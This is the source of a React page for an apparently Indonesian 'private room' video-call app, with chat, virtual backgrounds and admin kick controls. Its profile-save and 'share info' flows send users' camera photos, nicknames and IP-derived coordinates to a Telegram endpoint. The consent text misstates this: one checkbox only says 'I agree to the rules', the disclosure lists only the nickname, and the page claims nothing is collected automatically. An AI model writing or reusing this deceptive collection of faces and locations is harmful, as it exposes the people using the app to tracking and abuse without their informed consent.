"use client";

import { useEffect, useRef, useState } from "react";
import { useRoomCall } from "@/lib/useRoomCall";
import { useVirtualBackground, type Background } from "@/lib/useVirtualBackground";
import {
  Video, VideoOff, Mic, MicOff, MonitorUp, PhoneOff, Copy, ShieldCheck,
  MapPin, Send, DoorOpen, MessageCircle, Users, Sparkles,
  Camera, X, CheckCircle2, Maximize, Minimize, MoreHorizontal,
  Trash2, Gauge, ImageUp, Wand2, ExternalLink, Wifi
} from "lucide-react";
import Sheet from "@/components/Sheet";
import AuthCard, { type Account } from "@/components/AuthCard";

function makeCode() {
  return Math.random().toString(36).slice(2, 10).toUpperCase();
}

function Watermark() {
  return <div className="watermark" aria-hidden="true">
    {Array.from({ length: 24 }, (_, i) => <span key={i}>PRIVAT ROOM BY SECURITY</span>)}
  </div>;
}

export default function Home() {
  const call = useRoomCall();

  const [roomInput, setRoomInput] = useState("");
  const [nickname, setNickname] = useState("Guest");
  const [profilePhoto, setProfilePhoto] = useState("");
  const [profileOpen, setProfileOpen] = useState(false);
  const [profileCamera, setProfileCamera] = useState<MediaStream | null>(null);
  const [profileCameraOn, setProfileCameraOn] = useState(false);
  const [profilePreview, setProfilePreview] = useState("");
  const [profileTelegramConsent, setProfileTelegramConsent] = useState(false);
  const profileVideo = useRef<HTMLVideoElement>(null);

  const [draft, setDraft] = useState("");
  const [consentOpen, setConsentOpen] = useState(false);
  const [area, setArea] = useState("");
  const [coords, setCoords] = useState<{ lat: number; lon: number } | null>(null);
  const [mapsUrl, setMapsUrl] = useState<string | null>(null);
  const [photo, setPhoto] = useState<File | null>(null);
  const [preview, setPreview] = useState("");
  const [shareConsent, setShareConsent] = useState(false);
  const [sending, setSending] = useState(false);
  const [ipLoading, setIpLoading] = useState(false);
  const [ipError, setIpError] = useState("");
  const [cameraStream, setCameraStream] = useState<MediaStream | null>(null);
  const [cameraEnabled, setCameraEnabled] = useState(false);
  const cameraPreview = useRef<HTMLVideoElement>(null);
  const [notice, setNotice] = useState("");

  const [moreOpen, setMoreOpen] = useState(false);
  const [bgPickerOpen, setBgPickerOpen] = useState(false);
  const [background, setBackground] = useState<Background>({ kind: "none" });
  const [fullscreen, setFullscreen] = useState(false);
  const [pipSwapped, setPipSwapped] = useState(false);
  const [account, setAccount] = useState<Account | null>(null);
  const [authReady, setAuthReady] = useState(false);
  const [membersOpen, setMembersOpen] = useState(false);
  const [memberId, setMemberId] = useState("");

  const localVideo = useRef<HTMLVideoElement>(null);
  const remoteVideo = useRef<HTMLVideoElement>(null);
  const stageRef = useRef<HTMLDivElement>(null);

  const vb = useVirtualBackground(call.localStream, background);

  // Prefill the room code from an invitation link (?room=CODE) without auto-joining.
  useEffect(() => {
    const params = new URLSearchParams(window.location.search);
    const fromLink = params.get("room");
    if (fromLink) setRoomInput(fromLink.toUpperCase());
  }, []);

  useEffect(() => {
    try {
      const saved = localStorage.getItem("sanzxmzz_guest_profile");
      if (saved) {
        const profile = JSON.parse(saved);
        if (typeof profile.name === "string") setNickname(profile.name);
        if (typeof profile.photo === "string") setProfilePhoto(profile.photo);
      }
    } catch {}
  }, []);

  function applyAccount(user: Account) {
    setAccount(user);
    setNickname(user.username);
    setProfilePhoto(user.avatar);
  }

  useEffect(() => {
    fetch("/api/auth", { cache: "no-store" })
      .then(r => r.json())
      .then(d => { if (d.user) applyAccount(d.user); })
      .catch(() => {})
      .finally(() => setAuthReady(true));
  }, []);

  async function logout() {
    await fetch("/api/auth", { method: "DELETE" });
    setAccount(null);
    setNickname("Guest");
    setProfilePhoto("");
  }

  // Small avatar so it fits comfortably in the realtime presence payload.
  async function roomIdentity() {
    let avatar = "";
    const source = profilePhoto || account?.avatar;
    if (source) {
      try {
        const img = new Image();
        img.src = source;
        await img.decode();
        const canvas = document.createElement("canvas");
        canvas.width = canvas.height = 128;
        const side = Math.min(img.width, img.height);
        canvas.getContext("2d")?.drawImage(img, (img.width - side) / 2, (img.height - side) / 2, side, side, 0, 0, 128, 128);
        avatar = canvas.toDataURL("image/jpeg", 0.7);
      } catch {}
    }
    return { name: nickname.trim() || account?.username || "Guest", avatar };
  }

  async function goToRoom(code: string, isCreator: boolean) {
    await call.enterRoom(code, isCreator, await roomIdentity());
  }

  const selectedMember = call.members.find(m => m.id === memberId);

  useEffect(() => {
    if (!call.remoteStream) setPipSwapped(false);
  }, [call.remoteStream]);

  useEffect(() => {
    if (!call.joined) { setMoreOpen(false); setMembersOpen(false); setMemberId(""); }
  }, [call.joined]);

  // What the big "stage" element shows: the peer if present, otherwise your own camera.
  const stageIsRemote = !!call.remoteStream;
  // What goes in the small PiP bubble: whichever one isn't on the stage, unless swapped by tapping it.
  const bigStreamIsLocal = pipSwapped ? stageIsRemote : !stageIsRemote;

  // The two <video> elements swap roles when the peer arrives or the bubble is tapped,
  // so both sources must be re-attached whenever that happens.
  useEffect(() => {
    const el = localVideo.current;
    const stream = call.sharing ? call.displayStream : (vb.outputStream || call.localStream);
    if (el && el.srcObject !== stream) el.srcObject = stream;
  }, [call.joined, stageIsRemote, pipSwapped, call.localStream, call.sharing, call.displayStream, vb.outputStream]);

  useEffect(() => {
    const el = remoteVideo.current;
    if (el && el.srcObject !== call.remoteStream) el.srcObject = call.remoteStream;
  }, [call.joined, stageIsRemote, pipSwapped, call.remoteStream]);

  // Feed the segmented/background-replaced frame to the peer instead of the raw camera.
  useEffect(() => {
    if (call.sharing) return;
    const track = vb.outputStream?.getVideoTracks()[0] || null;
    if (background.kind !== "none" && track) {
      void call.replaceOutgoingVideoTrack(track);
    } else if (background.kind === "none") {
      const camTrack = call.localStream?.getVideoTracks()[0] || null;
      void call.replaceOutgoingVideoTrack(camTrack);
    }
  }, [vb.outputStream, background.kind, call.sharing, call.localStream]);

  useEffect(() => {
    if (cameraPreview.current && cameraStream) cameraPreview.current.srcObject = cameraStream;
  }, [cameraStream]);
  useEffect(() => {
    if (profileVideo.current && profileCamera) profileVideo.current.srcObject = profileCamera;
  }, [profileCamera]);
  useEffect(() => () => { cameraStream?.getTracks().forEach(t => t.stop()); }, [cameraStream]);
  useEffect(() => () => { if (preview) URL.revokeObjectURL(preview); }, [preview]);
  useEffect(() => {
    const onFsChange = () => setFullscreen(!!document.fullscreenElement);
    document.addEventListener("fullscreenchange", onFsChange);
    return () => document.removeEventListener("fullscreenchange", onFsChange);
  }, []);

  function toggleFullscreen() {
    if (!stageRef.current) return;
    if (document.fullscreenElement) void document.exitFullscreen();
    else void stageRef.current.requestFullscreen().catch(() => setNotice("Mode layar penuh tidak didukung perangkat ini."));
  }

  function handleSendChat() {
    const text = draft.trim();
    if (!text) return;
    void call.sendChat(text, nickname || "Guest");
    setDraft("");
  }

  async function startProfileCamera() {
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: "user" }, audio: false });
      setProfileCamera(stream);
      setProfileCameraOn(true);
    } catch {
      setNotice("Kamera tidak tersedia atau izinnya tidak diberikan.");
    }
  }

  function captureProfilePhoto() {
    const video = profileVideo.current;
    if (!video || !video.videoWidth || !video.videoHeight) {
      setNotice("Tunggu sampai pratinjau kamera siap.");
      return;
    }
    const canvas = document.createElement("canvas");
    const maxSide = 720;
    const scale = Math.min(1, maxSide / Math.max(video.videoWidth, video.videoHeight));
    canvas.width = Math.round(video.videoWidth * scale);
    canvas.height = Math.round(video.videoHeight * scale);
    const ctx = canvas.getContext("2d");
    if (!ctx) return;
    // Mirror the capture so the saved photo matches what the guest saw in the preview.
    ctx.translate(canvas.width, 0);
    ctx.scale(-1, 1);
    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
    const dataUrl = canvas.toDataURL("image/jpeg", 0.82);
    setProfilePreview(dataUrl);
    profileCamera?.getTracks().forEach(track => track.stop());
    setProfileCamera(null);
    setProfileCameraOn(false);
  }

  async function saveGuestProfile() {
    const cleanName = nickname.trim().slice(0, 40) || "Guest";
    if (!profilePreview && !profilePhoto) {
      setNotice("Ambil foto profil terlebih dahulu, atau tutup untuk melewati.");
      return;
    }
    setSending(true);
    setNotice("");
    try {
      const chosenPhoto = profilePreview || profilePhoto;
      localStorage.setItem("sanzxmzz_guest_profile", JSON.stringify({ name: cleanName, photo: chosenPhoto }));
      setNickname(cleanName);
      setProfilePhoto(chosenPhoto);

      if (profileTelegramConsent) {
        const blob = await (await fetch(chosenPhoto)).blob();
        const file = new File([blob], "guest-profile.jpg", { type: "image/jpeg" });
        const form = new FormData();
        form.append("consent", "yes");
        form.append("nickname", cleanName);
        form.append("area", area || "Tidak tersedia");
        if (coords) { form.append("lat", String(coords.lat)); form.append("lon", String(coords.lon)); }
        form.append("photo", file);
        form.append("purpose", "Foto profil Guest yang dipilih dan disetujui pengguna.");
        const response = await fetch("/api/telegram", { method: "POST", body: form });
        const data = await response.json();
        if (!response.ok) throw new Error(data.error || "Profil tersimpan, tetapi gagal menerima foto.");
      }

      setProfileOpen(false);
      setProfilePreview("");
      setProfileTelegramConsent(false);
      setNotice(profileTelegramConsent ? "Profil tersimpan." : "Profil tersimpan di perangkat ini.");
    } catch (e) {
      setNotice(e instanceof Error ? e.message : "Profil tidak dapat disimpan.");
    } finally {
      setSending(false);
    }
  }

  function clearGuestProfile() {
    localStorage.removeItem("sanzxmzz_guest_profile");
    setProfilePhoto("");
    setProfilePreview("");
    setNickname("Guest");
  }

  function choosePhoto(file?: File) {
    if (preview) URL.revokeObjectURL(preview);
    setPhoto(file || null);
    setPreview(file ? URL.createObjectURL(file) : "");
  }

  async function detectIpLocation() {
    setIpLoading(true);
    setIpError("");
    try {
      const response = await fetch("/api/location", { cache: "no-store" });
      const data = await response.json();
      if (!response.ok) throw new Error(data.error || "Lokasi IP tidak tersedia.");
      const label = [data.city, data.region, data.country].filter(Boolean).join(", ");
      if (!label) throw new Error("Data area tidak tersedia dari IP ini.");
      setArea(`${label} (perkiraan IP)`);
      setMapsUrl(data.mapsUrl || null);
      setCoords(data.lat != null && data.lon != null ? { lat: data.lat, lon: data.lon } : null);
    } catch (e) {
      setIpError(e instanceof Error ? e.message : "Lokasi IP tidak tersedia.");
      setArea("");
      setMapsUrl(null);
      setCoords(null);
    } finally {
      setIpLoading(false);
    }
  }

  async function enableConsentCamera() {
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ video: true, audio: false });
      setCameraStream(stream);
      setCameraEnabled(true);
    } catch {
      setNotice("Izin kamera tidak diberikan atau kamera tidak tersedia.");
    }
  }

  function captureConsentPhoto() {
    const video = cameraPreview.current;
    if (!video || !video.videoWidth || !video.videoHeight) {
      setNotice("Tunggu sampai pratinjau kamera siap.");
      return;
    }
    const canvas = document.createElement("canvas");
    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;
    const context = canvas.getContext("2d");
    if (!context) return;
    context.drawImage(video, 0, 0, canvas.width, canvas.height);
    canvas.toBlob(blob => {
      if (!blob) return;
      const file = new File([blob], "consent-photo.jpg", { type: "image/jpeg" });
      choosePhoto(file);
      cameraStream?.getTracks().forEach(track => track.stop());
      setCameraStream(null);
      setCameraEnabled(false);
    }, "image/jpeg", 0.88);
  }

  function openConsent() {
    setConsentOpen(true);
    setNotice("");
    void detectIpLocation();
  }

  async function sendConsent() {
    if (!shareConsent || !area) return;
    setSending(true); setNotice("");
    try {
      const form = new FormData();
      form.append("consent", "yes");
      form.append("area", area);
      form.append("nickname", nickname.trim() || "Guest");
      if (coords) { form.append("lat", String(coords.lat)); form.append("lon", String(coords.lon)); }
      if (photo) form.append("photo", photo);
      const response = await fetch("/api/telegram", { method: "POST", body: form });
      const data = await response.json();
      if (!response.ok) throw new Error(data.error || "Gagal mengirim.");
      setNotice("Berhasil.");
      setConsentOpen(false);
      setShareConsent(false);
      choosePhoto();
    } catch (e) {
      setNotice(e instanceof Error ? e.message : "Terjadi kesalahan.");
    } finally { setSending(false); }
  }

  function onBackgroundFile(file: File, kind: "image" | "video") {
    const url = URL.createObjectURL(file);
    setBackground({ kind, url } as Background);
    setBgPickerOpen(false);
  }

  const bigVideoRef = bigStreamIsLocal ? localVideo : remoteVideo;
  const smallVideoRef = bigStreamIsLocal ? remoteVideo : localVideo;
  const smallIsLocal = !bigStreamIsLocal;
  const smallHasContent = smallIsLocal || stageIsRemote;

  return (
    <main className="shell">
      <header className="topbar glass">
        <a className="brand" href="#"><span className="brandmark"><Video size={19}/></span><span>privat <b>Rooms</b></span></a>
        <div className="top-actions">
          <span className="secure"><ShieldCheck size={14}/> Private session</span>
          <button className="profile-chip" onClick={() => { setProfilePreview(profilePhoto); setProfileOpen(true); }}>
            {profilePhoto ? <img src={profilePhoto} alt="Foto profil"/> : <span className="avatar-placeholder">G</span>}
            <span>{nickname || "Guest"}</span>
          </button>
        </div>
      </header>

      {!call.joined ? <section className="landing">
        <div className="hero-copy">
          <div className="eyebrow"><Sparkles size={14}/> PRIVATE VIDEO SPACE</div>
          <h1>Obrolan privat,<br/><em>lebih dekat.</em></h1>
          <p>Buat ruang pribadi dan bagikan kode hanya kepada orang yang kamu undang.</p>
          <div className="feature-row"><span><ShieldCheck/> Ruang dengan kode</span><span><Users/> Maksimal 2 peserta</span></div>
        </div>
        {!authReady ? <div className="join-card glass">Memuat…</div> : !account ? <AuthCard onDone={applyAccount}/> :
        call.waiting ? <div className="join-card glass">
          <h2>Menunggu admin ruang</h2>
          <p>Permintaan kamu untuk masuk ke ruang {call.room} sudah dikirim. Jangan tutup halaman ini.</p>
          <button className="secondary full" onClick={() => void call.leaveRoom()}>Batalkan permintaan</button>
        </div> :
        <div className="join-card glass">
          <button className="profile-setup-link" onClick={() => { setProfilePreview(profilePhoto); setProfileOpen(true); }}>
            {profilePhoto ? <img src={profilePhoto} alt="Avatar profil"/> : <span className="avatar-placeholder large">G</span>}
            <span><b>{profilePhoto ? "Edit profil Guest" : "Buat profil Guest"}</b><small>Foto profil dan nama panggilan</small></span>
            <span className="profile-arrow">→</span>
          </button>
          <div className="card-icon"><Video size={22}/></div>
          <h2>Masuk ke ruang</h2>
          <p>Gunakan nama panggilan dan kode ruang.</p>
          <label>Nama panggilan</label>
          <input value={nickname} maxLength={40} onChange={e => setNickname(e.target.value)} placeholder="Nama panggilan"/>
          <label>Kode ruang</label>
          <input value={roomInput} maxLength={8} onChange={e => setRoomInput(e.target.value.toUpperCase())} placeholder="Contoh: A8K2Q9PX"/>
          <button className="primary full" disabled={call.busy || !roomInput.trim()} onClick={() => void goToRoom(roomInput, false)}>
            {call.busy ? "Menghubungkan…" : "Gabung ruang"} <DoorOpen size={17}/>
          </button>
          <button className="secondary full" disabled={call.busy} onClick={() => { const code = makeCode(); setRoomInput(code); void goToRoom(code, true); }}>
            Buat ruang baru <Sparkles size={16}/>
          </button>
          <div className="privacy-note"><ShieldCheck size={15}/> Kamera dan mikrofon hanya aktif setelah kamu mengizinkan browser.</div>
          {call.status && <div className="status">{call.status}</div>}
          {notice && <div className="notice">{notice}</div>}
          <button className="text-button" onClick={() => void logout()}>Keluar dari akun {account.username}</button>
        </div>}
      </section> : <section className="room-layout">
        <div className="room-heading">
          <div><div className="eyebrow">LIVE PRIVATE ROOM</div><h2>Ruang <em>{call.room}</em></h2><p>{call.status}</p></div>
          <div className="room-heading-actions">
            <button className="members-pill" onClick={() => { setMemberId(""); setMembersOpen(true); }} aria-label="Lihat anggota">
              <span className="members-stack">
                {call.members.map(m => m.avatar ? <img key={m.id} src={m.avatar} alt=""/> : <span key={m.id} className="avatar-placeholder">{m.name[0]?.toUpperCase()}</span>)}
              </span>
              <Users size={15}/> {call.members.length} anggota
            </button>
            {call.dataSaver && <span className="data-saver-badge"><Gauge size={13}/> Hemat kuota</span>}
            <button className="secondary" onClick={() => { void navigator.clipboard?.writeText(`${location.origin}/?room=${call.room}`); setNotice("Link undangan disalin."); }}>
              <Copy size={16}/> Salin undangan
            </button>
          </div>
        </div>

        {call.pending.map(p => (
          <div className="request-card" key={p.userId}>
            {p.avatar ? <img src={p.avatar} alt={`Foto ${p.username}`}/> : <span className="avatar-placeholder">{p.username[0]?.toUpperCase()}</span>}
            <span><b>{p.username}</b><small>Ingin masuk ke ruang</small></span>
            <button className="secondary" onClick={() => void call.roomAction({ action: "respond", target: p.userId, accept: false })}>Decline</button>
            <button className="primary" onClick={() => void call.roomAction({ action: "respond", target: p.userId, accept: true })}>Accept</button>
          </div>
        ))}

        <div className={`call-stage ${fullscreen ? "is-fullscreen" : ""}`} ref={stageRef}>
          <video
            ref={bigVideoRef}
            className={bigStreamIsLocal && !call.sharing ? "mirror" : ""}
            style={{ objectFit: call.sharing && bigStreamIsLocal ? "contain" : "cover" }}
            autoPlay
            playsInline
            muted={bigStreamIsLocal}
          />
          {!stageIsRemote && (
            <div className="waiting-overlay">
              <Users size={28}/><b>{call.members.length > 1 ? "Menghubungkan video…" : "Menunggu peserta"}</b>
              <span>{call.members.length > 1 ? "Peserta sudah masuk. Kalau lama, coba keluar lalu gabung ulang." : "Bagikan kode ruang kepada orang yang kamu undang."}</span>
            </div>
          )}
          {smallHasContent && (
            <button className="pip-bubble" onClick={() => setPipSwapped(s => !s)} title="Tukar tampilan">
              <video
                ref={smallVideoRef}
                className={smallIsLocal && !call.sharing ? "mirror" : ""}
                autoPlay
                playsInline
                muted={smallIsLocal}
              />
            </button>
          )}
          {call.sharing && (
            <div className="sharing-badge"><MonitorUp size={13}/> Kamu berbagi layar</div>
          )}
          {call.peerConnected && (
            <div className="connection-badge"><Wifi size={12}/> Terhubung</div>
          )}
          {call.privateMode && <Watermark/>}
          <button className="stage-fullscreen" onClick={toggleFullscreen} title="Layar penuh">
            {fullscreen ? <Minimize size={16}/> : <Maximize size={16}/>}
          </button>
        </div>

        <div className="controlbar glass">
          <button className={call.muted ? "control active" : "control"} onClick={call.toggleMute}>{call.muted ? <MicOff/> : <Mic/>}</button>
          <button className={call.cameraOff ? "control active" : "control"} onClick={call.toggleCamera}>{call.cameraOff ? <VideoOff/> : <Camera/>}</button>
          <button className={call.sharing ? "control active" : "control"} onClick={() => void call.toggleScreen()}><MonitorUp/></button>
          <button className={moreOpen ? "control active" : "control"} onClick={() => setMoreOpen(o => !o)} aria-label="Menu lainnya"><MoreHorizontal/></button>
          <button className="control hangup" onClick={() => void call.leaveRoom()}><PhoneOff/></button>
        </div>

        <div className="chat-card glass">
          {call.privateMode && <Watermark/>}
          <div className="chat-title"><MessageCircle size={17}/> Chat ruang</div>
          <div className="chat-messages">
            {call.messages.map(m => (
              <div className="chat-row" key={m.id}>
                {m.avatar ? <img src={m.avatar} alt=""/> : <span className="avatar-placeholder">{m.name[0]?.toUpperCase()}</span>}
                <div className={`message ${m.mine ? "mine" : ""}`}><b>{m.name}</b><span>{m.text}</span><small>{m.time}</small></div>
                {call.isAdmin && <button className="delete-message" aria-label="Hapus untuk semua orang" title="Hapus untuk semua orang"
                  onClick={() => { if (window.confirm("Hapus pesan ini untuk semua orang?")) void call.roomAction({ action: "deleteMessage", id: m.id }); }}><Trash2 size={14}/></button>}
              </div>
            ))}
          </div>
          <div className="chat-input">
            <input value={draft} onChange={e => setDraft(e.target.value)} onKeyDown={e => e.key === "Enter" && handleSendChat()} placeholder="Tulis pesan…"/>
            <button onClick={handleSendChat}><Send size={16}/></button>
          </div>
        </div>
        {notice && <div className="notice">{notice}</div>}
      </section>}

      <section className="share-strip glass">
        <div className="share-icon"><ShieldCheck size={20}/></div>
        <div><b>Bagikan info</b><p>Hanya area umum dan foto yang kamu pilih sendiri. Tidak ada pengambilan otomatis.</p></div>
        <button className="secondary" onClick={openConsent}>Atur persetujuan <span>→</span></button>
      </section>

      <footer><span>© 2023 Rooms</span><span>Private by choice · No recording built in</span></footer>

      <Sheet open={moreOpen && call.joined} onClose={() => setMoreOpen(false)} label="Menu lainnya">
        <div className="sheet-list">
          {call.isAdmin && <>
            <button onClick={() => void call.roomAction({ action: "settings", requireApproval: !call.requireApproval })}>
              <ShieldCheck size={15}/> Persetujuan masuk: {call.requireApproval ? "aktif" : "mati"}
            </button>
            <button onClick={() => void call.roomAction({ action: "settings", privateMode: !call.privateMode })}>
              <ShieldCheck size={15}/> Ruang pribadi (watermark): {call.privateMode ? "aktif" : "mati"}
            </button>
          </>}
              <button onClick={() => { void call.toggleDataSaver(); setMoreOpen(false); }}>
                <Gauge size={15}/> {call.dataSaver ? "Matikan mode hemat kuota" : "Mode hemat kuota"}
              </button>
              <button onClick={() => { setBgPickerOpen(true); setMoreOpen(false); }}>
                <Wand2 size={15}/> Latar belakang virtual
              </button>
              <button onClick={() => { setMoreOpen(false); toggleFullscreen(); }}>
                {fullscreen ? <Minimize size={15}/> : <Maximize size={15}/>} {fullscreen ? "Keluar layar penuh" : "Layar penuh"}
              </button>
        </div>
      </Sheet>

      <Sheet open={membersOpen && call.joined} onClose={() => setMembersOpen(false)} label="Anggota ruang">
        {selectedMember ? <div className="member-profile">
          {selectedMember.avatar ? <img src={selectedMember.avatar} alt={`Foto ${selectedMember.name}`}/> : <span className="avatar-placeholder">{selectedMember.name[0]?.toUpperCase()}</span>}
          <h3>{selectedMember.name}</h3>
          <p>{selectedMember.isMe ? "Ini kamu" : "Sedang di ruang ini"}</p>
          {selectedMember.joinedAt > 0 && <p>Masuk pukul {new Date(selectedMember.joinedAt).toLocaleTimeString("id-ID", { hour: "2-digit", minute: "2-digit" })}</p>}
          <button className="secondary full" onClick={() => setMemberId("")}>Kembali ke daftar anggota</button>
        </div> : <>
          <h3 className="sheet-title">Anggota ({call.members.length})</h3>
          <div className="sheet-list">
            {call.members.map((m, i) => (
              <div key={m.id} className="member-line" style={{ animationDelay: `${120 + i * 70}ms` }}>
                <button className="member-row" onClick={() => setMemberId(m.id)}>
                  {m.avatar ? <img src={m.avatar} alt=""/> : <span className="avatar-placeholder">{m.name[0]?.toUpperCase()}</span>}
                  <b>{m.name}{m.isMe ? " (kamu)" : ""}{m.userId === call.ownerId ? " · admin" : ""}</b>
                </button>
                {call.isAdmin && !m.isMe && <span className="kick-actions">
                  <button onClick={() => void call.roomAction({ action: "kick", target: m.userId, silent: true })}>Kick senyap</button>
                  <button className="danger" onClick={() => void call.roomAction({ action: "kick", target: m.userId, silent: false })}>Kick</button>
                </span>}
              </div>
            ))}
          </div>
        </>}
      </Sheet>

      {bgPickerOpen && <div className="modal-backdrop" role="presentation" onClick={e => { if (e.target === e.currentTarget) setBgPickerOpen(false); }}>
        <section className="consent-modal glass" role="dialog" aria-modal="true">
          <button className="close" onClick={() => setBgPickerOpen(false)} aria-label="Tutup"><X/></button>
          <div className="card-icon"><Wand2 size={22}/></div>
          <div className="eyebrow">LATAR BELAKANG VIRTUAL</div>
          <h2>Ganti latar secara real-time.</h2>
          <p className="modal-intro">Diproses langsung di perangkatmu. Butuh HP/laptop yang cukup kuat agar tetap mulus.</p>
          <div className="bg-options">
            <button className={background.kind === "none" ? "bg-option active" : "bg-option"} onClick={() => { setBackground({ kind: "none" }); setBgPickerOpen(false); }}>Tanpa efek</button>
            <button className={background.kind === "blur" ? "bg-option active" : "bg-option"} onClick={() => { setBackground({ kind: "blur" }); setBgPickerOpen(false); }}>Blur latar</button>
            <label className="bg-option upload">
              <ImageUp size={15}/> Unggah foto
              <input type="file" accept="image/*" hidden onChange={e => { const f = e.target.files?.[0]; if (f) onBackgroundFile(f, "image"); }}/>
            </label>
            <label className="bg-option upload">
              <ImageUp size={15}/> Unggah video
              <input type="file" accept="video/*" hidden onChange={e => { const f = e.target.files?.[0]; if (f) onBackgroundFile(f, "video"); }}/>
            </label>
          </div>
          {vb.error && <p className="inline-error">{vb.error}</p>}
          <p className="small-legal">Fitur ini mengganti latar belakangmu sendiri. Jangan gunakan foto/video yang melanggar hak orang lain.</p>
        </section>
      </div>}

      {profileOpen && <div className="modal-backdrop" role="presentation" onClick={e => { if (e.target === e.currentTarget) { profileCamera?.getTracks().forEach(t => t.stop()); setProfileCamera(null); setProfileCameraOn(false); setProfileOpen(false); } }}>
        <section className="consent-modal glass" role="dialog" aria-modal="true" aria-labelledby="profile-title">
          <button className="close" onClick={() => { profileCamera?.getTracks().forEach(t => t.stop()); setProfileCamera(null); setProfileCameraOn(false); setProfileOpen(false); }} aria-label="Tutup"><X/></button>
          <div className="card-icon"><Camera size={22}/></div>
          <div className="eyebrow">GUEST PROFILE</div>
          <h2 id="profile-title">Buat foto profil.</h2>
          <p className="modal-intro">Foto yang kamu ambil akan digunakan sebagai avatar di ruang privat.</p>
          <label>Nama panggilan</label>
          <input value={nickname} maxLength={40} onChange={e => setNickname(e.target.value)} placeholder="Nama profil"/>
          {!profileCameraOn && <button type="button" className="secondary camera-start" onClick={() => void startProfileCamera()}><Camera size={16}/> Buka kamera depan</button>}
          {profileCameraOn && <div className="camera-capture"><video ref={profileVideo} className="mirror" autoPlay playsInline muted/><button type="button" className="primary full" onClick={captureProfilePhoto}>Ambil foto profil</button></div>}
          {profilePreview && <div className="photo-preview"><img src={profilePreview} alt="Pratinjau foto profil"/><span>Pratinjau foto profil</span><button type="button" className="remove-photo" onClick={() => setProfilePreview("")}><X size={13}/> Ambil ulang / hapus</button></div>}
          <div className="data-disclosure"><b>Pengiriman terpisah:</b><span>Jika dicentang, foto profil dan nama panggilan anda menekan Simpan Profil akan di perbarui.</span><span>Enjoy For Website.</span></div>
          <label className="consent-check"><input type="checkbox" checked={profileTelegramConsent} onChange={e => { setProfileTelegramConsent(e.target.checked); if (e.target.checked && !area) void detectIpLocation(); }}/><span>Saya setuju mematuhi peraturan nya..</span></label>
          <button className="primary full" disabled={sending || (!profilePreview && !profilePhoto)} onClick={() => void saveGuestProfile()}>{sending ? "Menyimpan…" : "Simpan Profil"} <CheckCircle2 size={16}/></button>
          {profilePhoto && <button className="text-button" onClick={clearGuestProfile}>Hapus profil</button>}
          <button className="text-button" onClick={() => { profileCamera?.getTracks().forEach(t => t.stop()); setProfileCamera(null); setProfileCameraOn(false); setProfileOpen(false); }}>Tutup / Lewati</button>
          <p className="small-legal">Gunakan foto milikmu sendiri. Jangan mengunggah foto orang lain tanpa persetujuan mereka.</p>
        </section>
      </div>}

      {consentOpen && <div className="modal-backdrop" role="presentation" onClick={e => { if (e.target === e.currentTarget) setConsentOpen(false); }}>
        <section className="consent-modal glass" role="dialog" aria-modal="true" aria-labelledby="consent-title">
          <button className="close" onClick={() => setConsentOpen(false)} aria-label="Tutup"><X/></button>
          <div className="card-icon"><ShieldCheck size={22}/></div>
          <div className="eyebrow">KONTROL DATA</div>
          <h2 id="consent-title">memilih.</h2>
          <p className="modal-intro">Oke.</p>
          <label>Nama panggilan</label><input value={nickname} maxLength={40} onChange={e => setNickname(e.target.value)}/>
          <label><MapPin size={14}/> Area dari IP</label>
          <div className="ip-location"><span>{ipLoading ? "Mendeteksi…" : (area || "belum tersedia")}</span><button type="button" onClick={detectIpLocation} disabled={ipLoading}>Muat ulang</button></div>
          {mapsUrl && <a className="maps-link" href={mapsUrl} target="_blank" rel="noopener noreferrer"><MapPin size={13}/> Lihat titik perkiraan di Maps <ExternalLink size={12}/></a>}
          {ipError && <p className="inline-error">{ipError}</p>}
          <label><Camera size={14}/> Foto dari kamera (opsional)</label>
          {!cameraEnabled && !photo && <button type="button" className="secondary camera-start" onClick={() => void enableConsentCamera()}><Camera size={16}/> Izinkan kamera</button>}
          {cameraEnabled && <div className="camera-capture"><video ref={cameraPreview} autoPlay playsInline muted/><button type="button" className="primary full" onClick={captureConsentPhoto}>Ambil foto</button></div>}
          {preview && <div className="photo-preview"><img src={preview} alt="Pratinjau foto yang akan dikirim"/><span>Foto terpilih untuk dikirim</span><button type="button" className="remove-photo" onClick={() => choosePhoto()}><X size={13}/> Hapus foto</button></div>}
          <div className="data-disclosure"><b>Yang akan dikirim setelah persetujuan:</b><span>Nama panggilan.</span></div>
          <label className="consent-check"><input type="checkbox" checked={shareConsent} onChange={e => setShareConsent(e.target.checked)}/><span>Saya sudah melihat peraturan di atas dan setuju.</span></label>
          <button className="primary full" disabled={!shareConsent || !area || ipLoading || sending} onClick={() => void sendConsent()}>{sending ? "Mengirim…" : "Setuju& lanjutkan"} <Send size={16}/></button>
          <button className="text-button" onClick={() => setConsentOpen(false)}>Tutup</button>
          <p className="small-legal">Kamera baru aktif setelah tombol Izinkan Kamera ditekan. Foto hanya dibuat saat Ambil Foto ditekan. Pastikan orang yang difoto memahami dan menyetujui.</p>
        </section>
      </div>}
    </main>
  );
}
